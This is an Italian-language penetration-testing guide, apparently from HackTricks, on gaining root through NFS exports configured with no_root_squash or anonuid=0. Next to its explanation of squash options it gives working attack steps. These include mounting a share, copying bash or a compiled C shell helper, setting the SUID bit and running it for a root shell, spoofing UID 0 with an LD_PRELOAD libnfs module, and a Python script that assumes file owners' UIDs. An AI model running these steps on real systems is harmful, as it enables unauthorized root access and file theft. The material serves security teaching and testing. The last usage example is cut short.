# <span class="translation-source-anchor" id="nfs-no-root-squash-misconfiguration-privilege-escalation"></span>Escalatione dei privilegi tramite configurazione errata di NFS senza root squash

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="squashing-basic-info"></span>Informazioni di base sullo squashing

Con NFS AUTH_SYS/AUTH_UNIX, il server basa i controlli dei permessi sui file sui valori `uid` e `gid` forniti in ogni richiesta RPC. Altri meccanismi di sicurezza, come Kerberos, usano credenziali diverse e il server può rimappare le credenziali numeriche prima di controllare i permessi.<sup>[[4]](#references)[[5]](#references)</sup>

- **`all_squash`**: Mappa ogni UID e GID all’account anonimo, che su Linux è `nobody` (65534) per impostazione predefinita. `no_all_squash` è l’impostazione predefinita per le richieste non root.<sup>[[4]](#references)</sup>
- **`root_squash`**: È l’impostazione predefinita su Linux e mappa le richieste con UID/GID 0 (root) all’account anonimo; gli altri UID e GID non vengono sottoposti a squash.<sup>[[4]](#references)</sup>
- **`no_root_squash`**: Disattiva lo squash di root, in modo che le richieste con UID/GID 0 possano essere valutate come root sul server.<sup>[[4]](#references)</sup>

Se un client autorizzato può montare un’esportazione scrivibile in **`/etc/exports`** configurata con **`no_root_squash`**, le sue richieste con UID/GID 0 possono scrivervi come utente root del server.<sup>[[4]](#references)</sup>

`root_squash` rimappa solo UID/GID 0; con AUTH_SYS, l’**UID/GID numerico diverso da zero** di un client autorizzato può comunque corrispondere a un altro account sul server. Un’esportazione scrivibile può quindi diventare un percorso tra utenti diversi anche con lo squash di root, se il client può creare un file con quell’identità numerica e il server consente l’accesso. Per un passaggio tramite SUID/SGID, verifica anche il proprietario del file risultante, i permessi di esecuzione, lo stato `nosuid` del mount del server, gli ACL e SELinux o altri criteri. Il percorso esportato, l’opzione `rw` o la sola corrispondenza del numero non dimostrano che il client sia autorizzato, che l’esportazione sia attiva o che i due host condividano la stessa mappatura effettiva delle identità. Esamina `/etc/exports` e i metadati locali senza apportare modifiche; durante l’enumerazione, non montare una nuova condivisione né creare un file di prova.<sup>[[4]](#references)[[5]](#references)</sup>

Per maggiori informazioni su **NFS** , consulta:

{{#ref}}
../../network-services-pentesting/nfs-service-pentesting.md
{{#endref}}

## <span class="translation-source-anchor" id="privilege-escalation"></span>Escalation dei privilegi

### <span class="translation-source-anchor" id="root-equivalent-anonymous-mapping"></span>Mappatura anonima equivalente a root

Non verificare solo la presenza di `no_root_squash`. Con `root_squash,anonuid=0,anongid=0`, la richiesta del client con UID/GID 0 viene sottoposta a squash e rimappata **nuovamente a root**. Con `all_squash,anonuid=0,anongid=0`, anche le identità dei client non root vengono mappate a root sul server. Su un’esportazione scrivibile `sec=sys`, entrambe le configurazioni possono fornire il meccanismo per creare un file di proprietà di root, usato nel passaggio SUID descritto sotto; restano comunque valide le restrizioni relative ai client autorizzati e al mount della macchina bersaglio.<sup>[[4]](#references)</sup>

Sul server, usa `exportfs -v` per esaminare l’esportazione attiva e le opzioni per il **client corrispondente**, tra cui `rw`, `sec=`, la modalità di squash e `anonuid`/`anongid`. Esamina anche `/etc/exports.d/*.exports` durante la revisione della configurazione; `/etc/exports` da solo potrebbe non essere completo.<sup>[[4]](#references)[[6]](#references)</sup>

```bash
# Example /etc/exports entries: squashed requests map to server UID 0
/srv/share 192.0.2.10(rw,sec=sys,root_squash,anonuid=0,anongid=0)
/srv/share 192.0.2.11(rw,sec=sys,all_squash,anonuid=0,anongid=0)
```

### <span class="translation-source-anchor" id="remote-exploit"></span>Exploit remoto

Opzione 1: uso di bash:
- Su un client autorizzato, monta un’esportazione scrivibile come root, copiaci **`/bin/bash`** , imposta il bit **SUID** ed eseguilo da un mount della macchina bersaglio che non usi `nosuid`.<sup>[[2]](#references)[[4]](#references)</sup>
    - Affinché il file caricato rimanga di proprietà di root, il server deve preservare l’UID 0 del client con **`no_root_squash`** oppure mappare la richiesta all’UID 0 con **`anonuid=0`**. Altrimenti, un binario SUID per un altro account è possibile solo se il client può crearlo o possederlo usando l'UID/GID numerico di quell'account.<sup>[[4]](#references)</sup>

```bash
#Attacker, as root user
mkdir /tmp/pe
mount -t nfs <IP>:<SHARED_FOLDER> /tmp/pe
cd /tmp/pe
cp /bin/bash .
chmod +s bash

#Victim
cd <SHAREDD_FOLDER>
./bash -p #ROOT shell
```

Opzione 2 con codice C compilato:
- Monta la directory da un client autorizzato, copia al suo interno un payload compilato che sfrutta i permessi SUID, imposta il bit **SUID** ed eseguilo dalla macchina vittima (vedi alcuni [payload C SUID](../processes-crontab-systemd-dbus/payloads-to-execute.md#c)).
    - Stesse restrizioni di prima

```bash
#Attacker, as root user
gcc payload.c -o payload
mkdir /tmp/pe
mount -t nfs <IP>:<SHARED_FOLDER> /tmp/pe
cd /tmp/pe
cp /tmp/payload .
chmod +s payload

#Victim
cd <SHAREDD_FOLDER>
./payload #ROOT shell
```

### <span class="translation-source-anchor" id="local-exploit"></span>Exploit locale

> [!TIP]
> Nota che, se riesci a creare un **tunnel dalla tua macchina a quella vittima, puoi comunque usare la versione remota per sfruttare questa escalation dei privilegi, inoltrando le porte necessarie**.\
> Il seguente trucco è utile quando `/etc/exports` limita l'esportazione all'IP della vittima: il client remoto non può montarla, ma la tecnica locale può operare attraverso la condivisione già montata sull'host autorizzato.<sup>[[2]](#references)</sup>\
> Per questo metodo libnfs senza privilegi, l'esportazione in **`/etc/exports`** deve usare il flag `insecure` affinché il processo possa usare una porta sorgente non riservata; `secure` è l'impostazione predefinita, anche se un processo in grado di associarsi a una porta riservata non ha bisogno di questa opzione.<sup>[[1]](#references)[[4]](#references)</sup>

### <span class="translation-source-anchor" id="basic-information"></span>Informazioni di base

Un client NFSv3 AUTH_UNIX include l'UID effettivo, il GID e i gruppi in ogni chiamata, e il server li usa per i controlli dei permessi. Questa tecnica locale sfrutta tale modello falsificando le credenziali RPC tramite [libnfs](https://github.com/sahlberg/libnfs); il suo modulo preload supporta la sovrascrittura dell'UID/GID nel contesto NFS.<sup>[[1]](#references)[[2]](#references)[[3]](#references)[[5]](#references)</sup>

#### <span class="translation-source-anchor" id="compiling-the-library"></span>Compilazione della libreria

L'esempio libnfs potrebbe richiedere modifiche per il kernel di destinazione; la procedura qui descritta specifica di commentare le chiamate di sistema fallocate prima di compilare il modulo preload.<sup>[[1]](#references)[[2]](#references)</sup>

```bash
./bootstrap
./configure
make
gcc -fPIC -shared -o ld_nfs.so examples/ld_nfs.c -ldl -lnfs -I./include/ -L./lib/.libs/
```

#### <span class="translation-source-anchor" id="conducting-the-exploit"></span>Esecuzione dell'exploit

L'esempio crea un piccolo helper C che avvia una shell, quindi lo colloca nella condivisione e usa `ld_nfs.so` con UID 0 nel contesto NFS per renderlo SUID-root.<sup>[[1]](#references)[[2]](#references)</sup>

1. **Compila il codice dell'exploit:**

```bash
cat pwn.c
int main(void){setreuid(0,0); system("/bin/bash"); return 0;}
gcc pwn.c -o a.out
```

2. **Colloca l'exploit nella condivisione e modificane i permessi falsificando l'UID**.<sup>[[1]](#references)[[2]](#references)</sup>

```bash
LD_NFS_UID=0 LD_LIBRARY_PATH=./lib/.libs/ LD_PRELOAD=./ld_nfs.so cp ../a.out nfs://nfs-server/nfs_root/
LD_NFS_UID=0 LD_LIBRARY_PATH=./lib/.libs/ LD_PRELOAD=./ld_nfs.so chown root: nfs://nfs-server/nfs_root/a.out
LD_NFS_UID=0 LD_LIBRARY_PATH=./lib/.libs/ LD_PRELOAD=./ld_nfs.so chmod o+rx nfs://nfs-server/nfs_root/a.out
LD_NFS_UID=0 LD_LIBRARY_PATH=./lib/.libs/ LD_PRELOAD=./ld_nfs.so chmod u+s nfs://nfs-server/nfs_root/a.out
```

3. **Esegui l'exploit per ottenere privilegi di root**.<sup>[[2]](#references)</sup>

```bash
/mnt/share/a.out
#root
```

### <span class="translation-source-anchor" id="bonus-nfshell-for-stealthy-file-access"></span>Bonus: NFShell per l'accesso discreto ai file

Una volta ottenuto l'accesso root, questo schema `nfsh.py` imposta l'UID effettivo sull'UID del file di destinazione prima di eseguire un comando, consentendo l'accesso senza modificare ricorsivamente la proprietà.<sup>[[2]](#references)</sup>

```python
#!/usr/bin/env python
# script from https://www.errno.fr/nfs_privesc.html
import sys
import os

def get_file_uid(filepath):
    try:
        uid = os.stat(filepath).st_uid
    except OSError as e:
        return get_file_uid(os.path.dirname(filepath))
    return uid

filepath = sys.argv[-1]
uid = get_file_uid(filepath)
os.setreuid(uid, uid)
os.system(' '.join(sys.argv[1:]))
```

Esegui così:

```bash
# ll ./mount/
drwxr-x---  6 1008 1009 1024 Apr  5  2017 9.3_old
```



## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [lnv42/libnfs](https://github.com/lnv42/libnfs)
- [2] [Un racconto di un'escalation dei privilegi NFS poco conosciuta](https://www.errno.fr/nfs_privesc.html)
- [3] [sahlberg/libnfs](https://github.com/sahlberg/libnfs)
- [4] [exports(5) — pagina del manuale di Linux](https://man7.org/linux/man-pages/man5/exports.5.html)
- [5] [RFC 1813: specifica del protocollo NFS versione 3](https://datatracker.ietf.org/doc/html/rfc1813)
- [6] [exportfs(8) — pagina del manuale di Linux](https://man7.org/linux/man-pages/man8/exportfs.8.html)
{{#include ../../banners/hacktricks-training.md}}
